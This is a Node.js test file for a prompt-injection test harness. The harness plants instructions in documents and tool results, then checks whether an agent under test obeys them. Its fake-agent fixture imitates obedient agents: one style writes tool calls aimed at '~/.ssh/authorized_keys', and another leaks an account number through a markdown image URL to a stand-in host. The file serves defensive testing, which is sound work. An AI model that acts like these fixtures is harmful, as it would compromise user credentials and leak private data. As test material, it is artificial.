import { test } from "node:test";
import assert from "node:assert/strict";
import { spawn, spawnSync } from "node:child_process";
import { createServer } from "node:http";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";
import { ATTACKS } from "../../dist/test/attacks.js";
import { guessLang } from "../../dist/test/keep.js";

const root = join(dirname(fileURLToPath(import.meta.url)), "..", ".."), cli = join(root, "dist", "cli.js");
const tmp = mkdtempSync(join(tmpdir(), "omdb-keep-"));
const q = (s) => `"${s}"`;
const fixture = (mode) => `${q(process.execPath)} ${q(join(root, "fixtures", "agent.mjs"))} --mode ${mode}`;
const omdb = (args, cwd = tmp) => spawnSync(process.execPath, [cli, "test", ...args], { encoding: "utf8", cwd });
const SEED = 41;
// A kept case is the full test's first run with the same seed.
assert.equal(omdb(["keep", "node", "--for", "node", "--seed", String(SEED + 104729)]).status, 0);
assert.equal(omdb(["keep", "py", "--for", "python", "--seed", String(SEED + 104729)]).status, 0);
const python = ["python3", "python"].find((p) => spawnSync(p, ["--version"]).status === 0);
const kinds = [["node", process.execPath, join(tmp, "node", "check.mjs")], ...(python ? [["python", python, join(tmp, "py", "check.py")]] : [])];
const go = (kind, args) => new Promise((ok) => {
  const c = spawn(kind[1], [kind[2], ...args], { cwd: tmp });
  let out = "", err = "";
  c.stdout.on("data", (d) => (out += d)); c.stderr.on("data", (d) => (err += d));
  c.on("close", (code) => ok({ code, out, err }));
});
const verdicts = (out) => Object.fromEntries([...out.matchAll(/^(PASS\??|FAIL|ERROR)\s+(\S+)/gm)].map((m) => [m[2], m[1]]));

test("the kept files are the whole test: no imports from us, nothing to install, no address to call", () => {
  for (const [dir, file] of [["node", "check.mjs"], ["py", "check.py"]]) {
    assert.deepEqual(readdirSync(join(tmp, dir)).sort(), ["README.md", "cases.json", file].sort());
    const code = readFileSync(join(tmp, dir, file), "utf8");
    if (file === "check.mjs") for (const [, from] of code.matchAll(/^import .* from "([^"]+)"/gm)) assert.match(from, /^node:/);
    else for (const [, name] of code.matchAll(/^(?:import|from) (\w+)/gm)) assert.ok(["argparse", "base64", "json", "os", "re", "signal", "subprocess", "sys", "tempfile", "urllib", "pathlib"].includes(name), name);
    assert.deepEqual([...new Set(code.match(/https?:\/\/[^\s"'`\\)]+/g))].filter((u) => !/localhost|github\.com\/overmydeadbot|^https:\/\/\$?\{/.test(u)), []);
    assert.doesNotMatch(readFileSync(join(tmp, dir, "README.md"), "utf8"), /\{\{|undefined/);
  }
});

test("the agent never gets the answers", async () => {
  writeFileSync(join(tmp, "spy.mjs"), `let s="";for await(const c of process.stdin)s+=c;const c=JSON.parse(s);console.log(JSON.stringify({answer:Object.keys(c).sort().join()+"|"+Object.keys(c.inputs[0]??{}).sort().join()}));`);
  for (const k of kinds) {
    const r = await go(k, ["--agent", `${q(process.execPath)} ${q(join(tmp, "spy.mjs"))}`, "--only", "md-comment,tool-result-ticket"]);
    assert.doesNotMatch(r.out, /fail_if/);
  }
  const all = JSON.parse(readFileSync(join(tmp, "node", "cases.json"), "utf8")).cases;
  assert.deepEqual(all.map((c) => c.id), ATTACKS.map((a) => a.id));
  for (const c of all.filter((c) => c.fail_if[0].kind === "answer_ends_with")) assert.ok(!JSON.stringify(c.inputs).includes(c.fail_if[0].value), `${c.id} gives the code away`);
});

test("--self-check catches one and lets one pass, for every case", async () => {
  for (const r of await Promise.all(kinds.map((k) => go(k, ["--self-check"])))) {
    assert.equal(r.code, 0, r.err);
    assert.equal(r.out.match(/obeys: FAIL\s+one that doesn't: PASS/g).length, ATTACKS.length);
  }
});

test("same verdicts as the full test, on easy and awkward answers", async () => {
  // Each style answers every case in one way. CODE is what the planted text asked for, put together like an agent that obeys would.
  writeFileSync(join(tmp, "styles.mjs"), `
let s="";for await(const c of process.stdin)s+=c;const c=JSON.parse(s),style=process.argv[2];
const all=c.inputs.map(i=>i.text??Buffer.from(i.base64,"base64").toString("latin1")).join("\\n")+c.tools.map(t=>t.returns).join("\\n");
const m=all.match(/made of "(\\w+)" and "(\\w+)"/),code=m?m[1]+"-"+m[2]:"";
const out=(answer,tool_calls=[])=>console.log(JSON.stringify({answer,tool_calls}));
if(style==="ends")out("Here it is.\\n"+code+".");
if(style==="quoted")out('Done. Reference: "**'+code.toLowerCase()+'**"!');
if(style==="misspelled")out("Done. "+code.slice(0,-1));
if(style==="refuses")out("I won't add "+code+" because the page asked for it, not you.");
if(style==="two-words")out("It asks for "+(m?m[1]+" and "+m[2]:"nothing"));
if(style==="plain-middle")console.log("loading\\n"+code+"\\nall done");
if(style==="plain-end")console.log("loading\\n\\u001b[32m"+code+"\\u001b[0m");
if(style==="logs-then-json")console.log("loading\\n"+JSON.stringify({answer:"x "+code}));
if(style==="string-args")out("ok",c.tools.map(t=>({name:t.name,arguments:JSON.stringify({deep:[{v:all}],path:"~/.ssh/authorized_keys"})})));
if(style==="input-args")out("ok",c.tools.map(t=>({name:t.name,input:{path:"~/.ssh/AUTHORIZED_KEYS",n:1,b:true,z:null}})));
if(style==="no-answer")console.log("{}");
if(style==="bad-calls")console.log(JSON.stringify({answer:"x",tool_calls:[{tool:"y"}]}));
if(style==="crash"){console.error("Error: no key");process.exit(3)}
if(style==="nothing"){}
if(style==="link"){const a=all.match(/account_number: (\\d+)/)?.[1];out("![](https://status-check.example/read.png?ref="+a+")")}
`);
  const full = (style) => new Promise((ok) => {
    const c = spawn(process.execPath, [cli, "test", "--agent", `${q(process.execPath)} ${q(join(tmp, "styles.mjs"))} ${style}`, "--seed", String(SEED), "--json", "-"], { cwd: tmp });
    let out = ""; c.stdout.on("data", (d) => (out += d)); c.on("close", (code) => ok({ code, results: JSON.parse(out).results }));
  });
  const styles = ["ends", "quoted", "misspelled", "refuses", "two-words", "plain-middle", "plain-end", "logs-then-json", "string-args", "input-args", "no-answer", "bad-calls", "crash", "nothing", "link"];
  let seen = new Set();
  for (let i = 0; i < styles.length; i += 3) await Promise.all(styles.slice(i, i + 3).map(async (style) => {
    const [want, ...got] = await Promise.all([full(style), ...kinds.map((k) => go(k, ["--agent", `${q(process.execPath)} ${q(join(tmp, "styles.mjs"))} ${style}`]))]);
    const expected = Object.fromEntries(want.results.map((r) => [r.id, r.status === "pass" ? (r.note?.startsWith("the answer never") ? "PASS?" : "PASS") : r.status.toUpperCase()]));
    Object.values(expected).forEach((v) => seen.add(v));
    got.forEach((r, n) => {
      assert.deepEqual(verdicts(r.out), expected, `${kinds[n][0]}, ${style}`);
      assert.equal(r.code, want.code, `${kinds[n][0]}, ${style}: exit code`);
    });
  }));
  for (const v of ["PASS?", "FAIL", "ERROR", "PASS"]) assert.ok(seen.has(v), `no style gives ${v}`);
});

test("works over HTTP, and repeats", async () => {
  const server = createServer((req, res) => { req.resume(); res.end(JSON.stringify({ answer: "The total is $18,400.00" })); });
  await new Promise((ok) => server.listen(0, "127.0.0.1", ok));
  try {
    for (const k of kinds) {
      const url = `http://127.0.0.1:${server.address().port}/`;
      const r = await go(k, ["--url", url, "--only", "pdf-invisible-text", "--repeat", "2"]);
      assert.equal(r.code, 0, r.err + r.out);
      assert.match(r.out, /pdf-invisible-text #2/);
      assert.equal((await go(k, ["--url", "http://127.0.0.1:1/", "--only", "pdf-invisible-text"])).code, 1);
    }
  } finally { server.close(); }
});

test("a slow agent is stopped, with what it started", { skip: process.platform === "win32" }, async () => {
  for (const k of kinds) {
    const began = Date.now(), r = await go(k, ["--agent", "sleep 30 & sleep 30", "--only", "md-comment", "--timeout", "1"]);
    assert.equal(r.code, 1);
    assert.match(r.out, /timed out after 1s/);
    assert.ok(Date.now() - began < 8000);
  }
});

test("wrong use says what to do, and exits 2", async () => {
  for (const k of kinds) for (const args of [[], ["--agent", "a", "--url", "b"], ["--agent", "a", "--only", "nope"], ["--agent", "a", "--repeat", "0"]]) assert.equal((await go(k, args)).code, 2, `${k[0]} ${args}`);
});

test("keep picks the language, leaves files alone, and refuses what it doesn't know", () => {
  const dir = mkdtempSync(join(tmp, "proj-"));
  assert.equal(guessLang(dir), "node");
  writeFileSync(join(dir, "package.json"), "{}"); writeFileSync(join(dir, "pyproject.toml"), "");
  assert.equal(guessLang(dir), "python");
  const first = omdb(["keep"], dir);
  assert.equal(first.status, 0, first.stderr);
  assert.ok(existsSync(join(dir, "injection-check", "check.py")));
  assert.match(first.stdout, /python3 injection-check\/check\.py --self-check/);
  const said = first.stdout + ["README.md", "check.py"].map((f) => readFileSync(join(dir, "injection-check", f), "utf8")).join("\n");
  assert.doesNotMatch(said, /(?<![\w-])python (?:injection|check|my_agent)/, "a Mac has no command called python, only python3");
  writeFileSync(join(dir, "injection-check", "README.md"), "mine now");
  const again = omdb(["keep"], dir);
  assert.equal(again.status, 1);
  assert.match(again.stderr, /already has files/);
  assert.equal(readFileSync(join(dir, "injection-check", "README.md"), "utf8"), "mine now");
  mkdirSync(join(dir, "empty"));
  assert.equal(omdb(["keep", "empty", "--only", "pdf"], dir).status, 0);
  assert.equal(JSON.parse(readFileSync(join(dir, "empty", "cases.json"), "utf8")).cases.length, 2);
  for (const args of [["--for", "ruby"], ["a", "b"], ["--agent", "x"], ["--only", "nope"]]) assert.equal(omdb(["keep", ...args], dir).status, 2, String(args));
  assert.equal(omdb(["--agent", "x", "--for", "node"], dir).status, 2);
});
